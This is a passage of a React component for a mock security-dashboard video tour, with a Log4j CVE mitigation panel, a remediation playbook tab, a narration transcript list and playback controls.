                  <div className="space-y-1 mt-2 text-zinc-400 leading-normal">
                    <div>• <strong>CVE Vector mapped:</strong> mitre_vulnerabilities_index_log4j_cve_2021_44228_checked</div>
                    <div>• <strong>Mitigation Policy:</strong> disable jndi lookup lookup or filter ingress properties using nginx firewall maps.</div>
                    <div>• <strong>Compliance SP Standards matched:</strong> NIST SP 800-53 IA-5 (Authenticator Management)</div>
                  </div>
                </div>
              </div>
            )}

            {/* TAB CONTENT: 5. PLAYBOOK DIRECTIONS DIRECTIVE (275-300s) */}
            {mockActiveTab === "playbook" && (
              <div className="flex-1 flex flex-col justify-between min-h-0 text-left">
                <div className="bg-zinc-900/60 border border-zinc-850 p-3 rounded-lg flex-1 flex flex-col justify-between">
                  <div className="flex justify-between items-center text-[9.5px] font-mono text-cyan-400 font-bold uppercase mb-2">
                    <span>COMPLIANT SECURITY PATCH ACTIONS</span>
                    <span className="text-[#00FF9C]">POSTURE: LEVEL A</span>
                  </div>

                  <div className="space-y-1.5 font-sans">
                    <div className="p-2.5 bg-zinc-950/80 border border-zinc-900 rounded flex justify-between items-center text-xs">
                      <div>
                        <h4 className="text-[10px] text-white font-mono font-bold">1. APPLY APACHE COMPONENT REMEDIATION PATCH</h4>
                        <p className="text-[9px] text-zinc-400 mt-0.5">Disable JNDI lookups parameter: log4j2.formatMsgNoLookups=true</p>
                      </div>
                      <span className="text-[8.5px] font-mono text-[#00FF9C] uppercase font-bold bg-[#00FF9C]/10 p-1 border border-[#00FF9C]/25 rounded">COMPLETED</span>
                    </div>

                    <div className="p-2.5 bg-zinc-950/80 border border-zinc-900 rounded flex justify-between items-center text-xs">
                      <div>
                        <h4 className="text-[10px] text-white font-mono font-bold">2. DEPLOY CONTAINMENT PROXY FILTERS</h4>
                        <p className="text-[9px] text-zinc-400 mt-0.5">{"Filter inbound headers containing JNDI LDAP lookup strings dynamically."}</p>
                      </div>
                      <span className="text-[8.5px] font-mono text-cyan-400 uppercase font-bold bg-cyan-950/20 p-1 border border-cyan-800/20 rounded">ENFORCED</span>
                    </div>
                  </div>
                </div>
              </div>
            )}

            {/* LIVE CONSOLE LOG RAIL (Constant visual terminal across tabs) */}
            <div className="mt-3.5 border-t border-zinc-900 pt-2 text-left">
              <span className="text-[8px] font-mono text-slate-500 uppercase flex items-center gap-1.5 mb-1.5">
                <Terminal className="w-3 h-3 text-cyan-400 animate-pulse" /> LIVE STREAM LOG COMPILER
              </span>
              <div className="h-16 bg-black border border-zinc-900 rounded p-1.5 font-mono text-[9px] leading-relaxed text-zinc-500 overflow-y-auto block space-y-0.5 select-text">
                {mockConsoleLogs.map((log, lIdx) => (
                  <div key={lIdx} className={log.includes("WARNING") ? "text-rose-400" : log.includes("Success") || log.includes("COMPLETED") || log.includes("verified") ? "text-[#00FF9C]" : "text-zinc-400"}>
                    {log}
                  </div>
                ))}
              </div>
            </div>

            {/* --- VISUAL VIRTUAL CURSOR ENGINE REPRESENTATION --- */}
            <div
              className="absolute pointer-events-none transition-all duration-300 ease-out z-30 flex flex-col items-start"
              style={{ left: `${cursorX}px`, top: `${cursorY}px` }}
            >
              {/* cursor click effect ring */}
              {cursorClicked && (
                <div className="absolute top-0 left-0 w-8 h-8 -mt-2.5 -ml-2.5 rounded-full border border-[#00FF9C] bg-[#00FF9C]/15 animate-ping" />
              )}
              {/* standard cursor hand/pointer icon */}
              <svg className={`w-5 h-5 text-[#00FF9C] drop-shadow-[0_2px_4px_rgba(0,0,0,0.5)] transition-transform ${cursorClicked ? "scale-90" : "scale-100"}`} viewBox="0 0 24 24" fill="currentColor">
                <path d="M7 2l2.3 8.3L17 12l-7.7 1.7L7 22l-1.7-8.3L1 12l2.3-1.7z" />
              </svg>
              {/* micro action banner label */}
              {cursorActionText && (
                <span className="mt-1 bg-zinc-950/90 border border-[#00FF9C]/20 px-1 py-0.5 rounded font-mono text-[8px] text-[#00FF9C] uppercase font-bold animate-pulse shadow-md whitespace-nowrap">
                  {cursorActionText}
                </span>
              )}
            </div>

          </div>

          {/* Subtitles low track */}
          <div className="bg-zinc-950 border-t border-zinc-900 p-3 flex flex-col items-center select-text min-h-[50px] justify-center relative">
            {currentSeg ? (
              <p className="text-[11.5px] font-sans text-[#00FF9C] text-center leading-relaxed max-w-2xl font-medium tracking-wide">
                🗣️ "{currentSeg.text}"
              </p>
            ) : (
              <p className="text-[10px] font-sans text-zinc-500 text-center uppercase tracking-wider">
                Click play button below to begin custom video tour and synthesis narration...
              </p>
            )}
          </div>

        </div>

        {/* Right Aspect: Complete structured Scrolling Scenario guides transcript */}
        <div className="lg:col-span-4 bg-zinc-950/90 rounded-lg border border-zinc-800 p-4 flex flex-col justify-between min-h-0 select-none">
          
          <div className="space-y-1.5 border-b border-zinc-900 pb-2.5">
            <h3 className="text-[10px] font-mono text-zinc-300 uppercase font-black flex items-center gap-1.5">
              <FileText className="w-3.5 h-3.5 text-cyan-400 animate-pulse" /> Full Narration Transcript
            </h3>
            <p className="text-[9.5px] font-sans text-slate-400 leading-normal">
              Follow along with the structured 5-minute storyboard sequence. Click any chapter block to fast-forward the playhead instantly!
            </p>
          </div>

          {/* Chapters scrolling grid */}
          <div className="flex-1 overflow-y-auto my-3 pr-1 space-y-2 text-left">
            {NARRATION_SEGMENTS.map((seg, idx) => {
              const isActive = currentTime >= seg.timeStart && currentTime < seg.timeEnd;
              return (
                <button
                  key={idx}
                  onClick={() => {
                    setCurrentTime(seg.timeStart);
                    lastSpokenSegmentIndexRef.current = null; // force speak
                  }}
                  className={`w-full p-2 rounded border text-left transition-all block ${
                    isActive
                      ? "border-[#00FF9C] bg-[#00FF9C]/5 text-white"
                      : "border-zinc-900 bg-zinc-900/10 hover:border-zinc-850 text-slate-400"
                  }`}
                >
                  <div className="flex justify-between items-center text-[7.5px] font-mono font-bold uppercase mb-1">
                    <span>SEGMENT {idx + 1}</span>
                    <span className={isActive ? "text-[#00FF9C]" : "text-slate-500"}>
                      {formatTime(seg.timeStart)} - {formatTime(seg.timeEnd)}
                    </span>
                  </div>
                  <p className="text-[9.5px] font-sans leading-normal font-medium">{seg.text}</p>
                </button>
              );
            })}
          </div>

          {/* Copy prompt option button */}
          <button
            onClick={() => {
              const copyStr = NARRATION_SEGMENTS.map((s, sIdx) => `[Segment ${sIdx + 1} // ${formatTime(s.timeStart)} - ${formatTime(s.timeEnd)}]\n${s.text}`).join('\n\n');
              navigator.clipboard.writeText(copyStr);
              alert("Narration transcript copied back to system clipboard!");
            }}
            className="w-full py-1.5 justify-center rounded border border-zinc-800 bg-zinc-900/80 hover:bg-zinc-850 hover:border-zinc-700 text-white font-mono text-[9.5px] uppercase font-bold flex items-center gap-1.5 transition-all cursor-pointer"
          >
            📋 Copy Complete Narration Script
          </button>
        </div>

      </div>

      {/* Low scrub play bar parameters */}
      <div className="bg-zinc-950 p-4 rounded-lg border border-zinc-900 select-none">
        
        {/* Timeline bar */}
        <div className="flex items-center gap-3 text-xs font-mono text-zinc-400 mb-3">
          <span>{formatTime(currentTime)}</span>
          <div
            onClick={handleProgressBarClick}
            className="flex-1 h-2 relative bg-zinc-900 border border-zinc-850 rounded cursor-pointer group"
          >
            {/* Filled display trail */}
            <div
              className="h-full bg-gradient-to-r from-cyan-400 to-[#00FF9C] rounded transition-all duration-300"
              style={{ width: `${(currentTime / 300) * 100}%` }}
            />
            {/* Marker anchors */}
            {NARRATION_SEGMENTS.filter((_, i) => i % 3 === 0).map((seg, sIdx) => (
              <div
                key={sIdx}
                className="absolute top-0 w-[1.5px] h-full bg-zinc-800"
                style={{ left: `${(seg.timeStart / 300) * 100}%` }}
              />
            ))}
          </div>
          <span>05:00</span>
        </div>

        {/* Players controller panel buttons */}
        <div className="flex flex-col sm:flex-row justify-between items-center gap-3">
          
          <div className="flex items-center gap-2">
            <button
              onClick={() => {
                setCurrentTime(prev => Math.max(0, prev - 10));
                lastSpokenSegmentIndexRef.current = null;
              }}
              className="px-2 py-1 rounded border border-zinc-800 bg-zinc-900 text-slate-300 hover:bg-zinc-855 hover:text-white transition-all font-mono text-[9px] uppercase font-bold cursor-pointer"
            >
              ⏪ -10s
            </button>

            <button
              onClick={handlePlayPause}
              className={`px-5 py-1.5 rounded font-mono text-[10px] font-black uppercase transition-all flex items-center gap-1.5 cursor-pointer ${
                isPlaying
                  ? 'bg-amber-500 text-black hover:bg-amber-400'
                  : 'bg-[#00FF9C] text-black hover:bg-[#00e68d] shadow-[0_0_12px_rgba(0,255,156,0.35)]'
              }`}
            >
              {isPlaying ? (
                <>
                  <Pause className="w-3.5 h-3.5 fill-black" /> Pause Tour
                </>
              ) : (
                <>
                  <Play className="w-3.5 h-3.5 fill-black" /> Play Tour Video
                </>
              )}
            </button>

            <button
              onClick={handleReset}
              className="px-2.5 py-1.5 rounded border border-zinc-800 bg-zinc-900 text-slate-400 hover:text-white transition-all font-mono font-bold text-[9.5px] uppercase cursor-pointer"
            >
              Reset
            </button>

            <button
              onClick={() => {
                setCurrentTime(prev => Math.min(299, prev + 10));
                lastSpokenSegmentIndexRef.current = null;
              }}
              className="px-2 py-1 rounded border border-zinc-800 bg-zinc-900 text-slate-300 hover:bg-zinc-855 hover:text-white transition-all font-mono text-[9px] uppercase font-bold cursor-pointer"
            >
              +10s ⏩
            </button>
          </div>

          <div className="flex items-center gap-3 font-mono">
            <div className="flex items-center gap-1 bg-zinc-900/60 border border-zinc-850 p-1 px-2.5 rounded text-[9px] text-zinc-400">
              <span className="w-1.5 h-1.5 rounded-full bg-[#00FF9C] animate-pulse" />
              VOICE SYNTHESIS: <span className="text-white font-bold">{selectedVoice ? "US ENGLISH PREMIUM" : "WEB AUDIO"}</span>
            </div>

            <button
              onClick={handleToggleMute}
              className={`px-3 py-1.5 rounded font-mono text-[9.5px] font-bold uppercase transition-all flex items-center gap-1 border cursor-pointer ${
                isMuted
                  ? 'border-red-500/30 bg-red-950/20 text-red-400'
                  : 'border-zinc-800 bg-zinc-900 text-slate-350 hover:bg-zinc-850 hover:text-white'
              }`}
            >
              {isMuted ? (
                <>
                  <VolumeX className="w-3.5 h-3.5 text-red-400" /> Sound Muted
                </>
              ) : (
                <>
                  <Volume2 className="w-3.5 h-3.5 text-[#00FF9C]" /> Sound On
                </>
              )}
            </button>
          </div>

        </div>
      </div>

    </div>
  );
}
